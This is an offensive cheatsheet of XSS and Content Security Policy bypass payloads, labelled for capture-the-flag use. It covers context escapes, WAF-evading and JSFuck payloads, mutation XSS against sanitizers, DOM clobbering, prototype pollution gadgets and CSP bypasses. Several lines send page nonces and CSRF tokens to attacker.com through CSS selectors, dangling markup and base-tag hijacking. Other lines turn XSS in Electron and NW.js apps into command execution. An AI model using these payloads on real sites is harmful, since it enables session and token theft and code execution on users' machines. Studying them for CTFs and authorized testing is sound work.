# Advanced XSS & CSP Bypasses Master Cheatsheet — CTF Edition
> Full offensive reference · DOM Clobbering · CSP Bypasses · Prototype Pollution · Dangling Markup

---

## TABLE OF CONTENTS
1. [Advanced Context Escapes](#1-advanced-context-escapes)
2. [WAF Bypasses & Exotic Payloads](#2-waf-bypasses--exotic-payloads)
   - 2.1 Without Parentheses
   - 2.2 Without Spaces
   - 2.3 Without Quotes or Alphanumerics (JSFuck)
   - 2.4 SVG & MathML Mutations (mXSS)
3. [DOM Clobbering](#3-dom-clobbering)
   - 3.1 Basic Clobbering (Window/Document)
   - 3.2 Nested Clobbering (Level 2+)
   - 3.3 Clobbering `form.elements`
4. [Client-Side Prototype Pollution to XSS](#4-client-side-prototype-pollution-to-xss)
   - 4.1 Finding the Source
   - 4.2 Finding the Gadget (Sink)
5. [Content Security Policy (CSP) Bypasses — The Full Arsenal](#5-content-security-policy-csp-bypasses--the-full-arsenal)
   - 5.1 `script-src 'self'` (Same-Origin Bypasses)
   - 5.2 Whitelisted CDNs / JSONP Endpoints
   - 5.3 AngularJS & Vue Framework Bypasses
   - 5.4 `strict-dynamic` Bypasses
   - 5.5 Nonce Stealing & Bypasses
   - 5.6 `base-uri` Hijacking
   - 5.7 Dangling Markup Injection (Data Exfiltration via HTML)
6. [XSS to RCE (Electron / NW.js / CEF)](#6-xss-to-rce-electron--nwjs--cef)
7. [Tooling & Resources](#7-tooling--resources)

---

## 1. Advanced Context Escapes

**Inside `<script>` tags:**
```javascript
// Breaking out of string assignments
";alert(1);//
'-alert(1)-'
"-alert(1)-"
\x3c/script\x3e<script>alert(1)</script> // Escaping via HTML parser instead of JS parser

// Inside Template Literals ` `
${alert(1)}
```

**Inside HTML Attributes:**
```html
" autofocus onfocus="alert(1)
" onmouseover="alert(1)
" onwheel="alert(1)" style="width:100%;height:100%;position:fixed;top:0;left:0;
" onpointerenter="alert(1) // Great for mobile/modern browsers
```

**Hidden Inputs / Unclickable elements:**
```html
<input type="hidden" accesskey="X" onclick="alert(1)"> // Triggered via Alt+Shift+X (Firefox) or Alt+X (Chrome)
<input type="hidden" onbeforeprint="alert(1)"> // Rare edge cases
```

---

## 2. WAF Bypasses & Exotic Payloads

### 2.1 Without Parentheses `()`
If `()` are blocked, use `location`, `onerror`, or Tag Functions.
```javascript
// Using location redirection:
location='javascript:alert%281%29';

// Using Tagged Template Literals (ES6):
alert`1`
setTimeout`alert\x281\x29`

// Using DOM Events:
onerror=alert;throw 1;
onload=alert;throw 1; // within specific contexts
```

### 2.2 Without Spaces
```html
<svg/onload=alert(1)>
<iframe/src="javascript:alert(1)">
<script>alert(1)</script>
<img/src=x/onerror=alert(1)>
```

### 2.3 JSFuck / Non-Alphanumeric
When all letters are blocked.
```javascript
// 'a'
(![]+[])[1]
// Execute alert(1) using only []()!+
[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]][([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]]((!![]+[])[+!+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+([][[]]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+!+[]]+(+[![]]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]])[+!+[]+[+!+[]]]+(!![]+[])[!+[]+!+[]+!+[]]+(+(!+[]+!+[]+!+[]+[+!+[]]))[(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]])[+!+[]+[+[]]]+([]+[])[([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]][([][[]]+[])[+!+[]]+(![]+[])[+!+[]]+((+[])[([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(![]+[])[!+[]+!+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]]+[])[+!+[]+[+!+[]]]+(!![]+[])[!+[]+!+[]+!+[]]]](!+[]+!+[]+!+[]+[!+[]+!+[]])+(![]+[])[+!+[]]+(![]+[])[!+[]+!+[]])()
// Tip: Use JSFuck encoders, but understand how they work (e.g., finding the 'a' in "false", 'e' in "true").
```

### 2.4 SVG & MathML Mutations (mXSS)
Useful for bypassing HTML sanitizers (like DOMPurify < 2.0.0 or custom regex filters) by forcing the browser to mutate the DOM structure upon parsing.
```html
<svg><style><g title="</style><script>alert(1)</script>">
<math><mi><code><style></code><script>alert(1)</script></style></mi></math>
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>
```

---

## 3. DOM Clobbering
Overwriting global variables (`window.propertyName` or `document.propertyName`) by injecting HTML elements with specific `id` or `name` attributes.

**Vulnerable pattern:**
```javascript
var scriptUrl = window.config || 'default.js';
loadScript(scriptUrl);
```

### 3.1 Basic Clobbering
```html
<!-- Clobber window.config -->
<a id="config" href="javascript:alert(1)"></a>
<!-- Now window.config.toString() == "javascript:alert(1)" -->
```

### 3.2 Nested Clobbering (Level 2+)
When you need to clobber `window.config.url` instead of just `window.config`. You can use nested forms/inputs or multiple `<a>` tags.

**Using multiple `<a>` tags (DOM tree hierarchy trick):**
```html
<a id="config"><a id="config" name="url" href="javascript:alert(1)"></a>
<!-- window.config.url -> javascript:alert(1) -->
```

**Using HTMLCollections (Clobbering `window.someArray[0]`):**
```html
<a id="someArray" href="javascript:alert(1)"></a>
<a id="someArray" href="javascript:alert(2)"></a>
<!-- someArray is now an HTMLCollection. someArray[0].href == alert(1) -->
```

### 3.3 Clobbering `form.elements`
If code does `document.forms[0].action`:
```html
<form>
  <input name="action" value="javascript:alert(1)">
</form>
<!-- document.forms[0].action evaluates to the input element, overriding the form's actual action attribute -->
```

---

## 4. Client-Side Prototype Pollution to XSS
Overwriting `Object.prototype` properties to alter JavaScript execution logic.

### 4.1 Finding the Source
Look for recursive merge functions, `$.extend()`, or URL query string parsers (like `qs` library).
```http
?__proto__[test]=1
?constructor[prototype][test]=1
```
Verify in console: `console.log(window.test)` -> `1`

### 4.2 Finding the Gadget (Sink)
Look for objects created without defaults, configuration objects, or scripts loading.

**Vulnerable JS:**
```javascript
let config = {};
// ... prototype pollution happens ...
if (config.transport_url) {
    let script = document.createElement('script');
    script.src = config.transport_url;
    document.body.appendChild(script);
}
```

**Payload:**
```http
?__proto__[transport_url]=data:,alert(1)
```

**Common framework gadgets (Vue/Angular/React):**
Use tools like **BlackFan/client-side-prototype-pollution** to find gadgets.
*Vue.js template compiler gadget:*
```http
?__proto__[v-if]=_c.constructor('alert(1)')()
```

---

## 5. Content Security Policy (CSP) Bypasses — The Full Arsenal

**Check CSP:** Look at the `Content-Security-Policy` HTTP response header.

### 5.1 `script-src 'self'` (Same-Origin Bypasses)
If `self` is allowed, and you can host/upload a file on the same domain (e.g., File Upload feature, profile picture):
```html
<script src="/uploads/avatars/payload.js"></script>
```
If the server serves JSONP endpoints on the same domain:
```html
<script src="/api/jsonp?callback=alert(1)"></script>
```

### 5.2 Whitelisted CDNs / JSONP Endpoints
If a CDN is whitelisted (e.g., `script-src https://cdnjs.cloudflare.com`), find an old vulnerable library or a JSONP endpoint hosted there.
```html
<!-- AngularJS CSTI via CDN -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.4.6/angular.js"></script>
<div ng-app> {{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}} </div>
```
Google APIs JSONP:
```html
<!-- CSP: script-src https://*.google.com -->
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)"></script>
```

### 5.3 AngularJS & Vue Framework Bypasses
If AngularJS/Vue is loaded, you can bypass CSP by injecting template expressions. Frameworks evaluate these expressions *internally*, bypassing CSP's inline script restrictions.

**AngularJS (CSP Bypass payload):**
```html
<input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'">
```
**Vue.js (CSP Bypass payload):**
```html
<div id="app">
  {{_c.constructor('alert(1)')()}}
</div>
```

### 5.4 `strict-dynamic` Bypasses
`strict-dynamic` allows scripts to load other scripts.
If DOMPurify is used, and a library like RequireJS is present:
```html
<!-- DOM Clobbering to bypass strict-dynamic via RequireJS -->
<script data-main="data:1,alert(1)" src="/path/to/require.js"></script>
```
Or if you can inject a `<script>` tag with the proper `nonce`, but inject it *before* the legit script, you might hijack the flow.

### 5.5 Nonce Stealing & Bypasses
If the CSP uses `'nonce-RANDOM'`, but you can read the DOM via CSS:

**CSS Exfiltration of Nonce:**
```css
/* Requires style-src 'unsafe-inline' or a controllable CSS file */
script[nonce^="a"] { background: url("http://attacker.com/?nonce_char=a"); }
script[nonce^="b"] { background: url("http://attacker.com/?nonce_char=b"); }
/* You must construct the nonce character by character using CSS attribute selectors */
```

**Dangling Markup to steal Nonce:**
```html
<script src="http://attacker.com/?
<!-- Next line is the legit script with the nonce -->
<script nonce="secret-123">
```

### 5.6 `base-uri` Hijacking
If `base-uri` is not restricted in the CSP, you can inject a `<base>` tag. This makes all relative URLs load from your attacker server.
```html
<base href="https://attacker.com/">
<!-- Now <script src="/js/main.js"></script> loads https://attacker.com/js/main.js -->
```

### 5.7 Dangling Markup Injection (Data Exfiltration via HTML)
When you can't execute JS at all (Strict CSP, no XSS), but you need to steal a CSRF token or secret on the page.

Inject an unclosed string or tag:
```html
<img src='http://attacker.com/log?data=
```
The browser will absorb all HTML after your injection (including hidden inputs, CSRF tokens, etc.) until it hits the next `'` or line break, sending it to your server!

If the target secret is inside a `<textarea>` or `<form>`, use `<form action="http://attacker.com">` and an injected `<input type="submit" autofocus>`.

---

## 6. XSS to RCE (Electron / NW.js / CEF)
If the web app is wrapped in a desktop application (Electron, NW.js), XSS is often an instant RCE if `nodeIntegration` is enabled.

**Electron (nodeIntegration: true):**
```javascript
require('child_process').exec('id', (e, stdout, stderr) => { alert(stdout); });
```

**Electron (Bypassing nodeIntegration via window.opener):**
If `nodeIntegration` is false, but `contextIsolation` is false, and you can open a new window:
```javascript
window.open('data:text/html,<script>window.opener.require("child_process").exec("calc")</script>');
```

**NW.js:**
```javascript
require('child_process').execSync('calc');
```

---

## 7. Tooling & Resources

```bash
# XSStrike (XSS Fuzzer)
git clone https://github.com/s0md3v/XSStrike
python xsstrike.py -u "http://TARGET/?q=query"

# CSP Evaluator
# https://csp-evaluator.withgoogle.com/

# JSONP Endpoints bypass list
# https://github.com/zigmaxim/JSONP-Bypass

# Client-Side Prototype Pollution Scanner
# Use the Chrome extension "PPScan" or:
# https://github.com/BlackFan/client-side-prototype-pollution

# DOMInvaders (Burp Suite Extension)
# Automatically finds DOM XSS, DOM Clobbering, and Prototype Pollution.

# Fetching all bypasses (PayloadsAllTheThings)
curl -s "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/README.md" | grep -i "bypass"
```

---
*Built for high-level CTF use. All payloads are for authorized security testing only.*
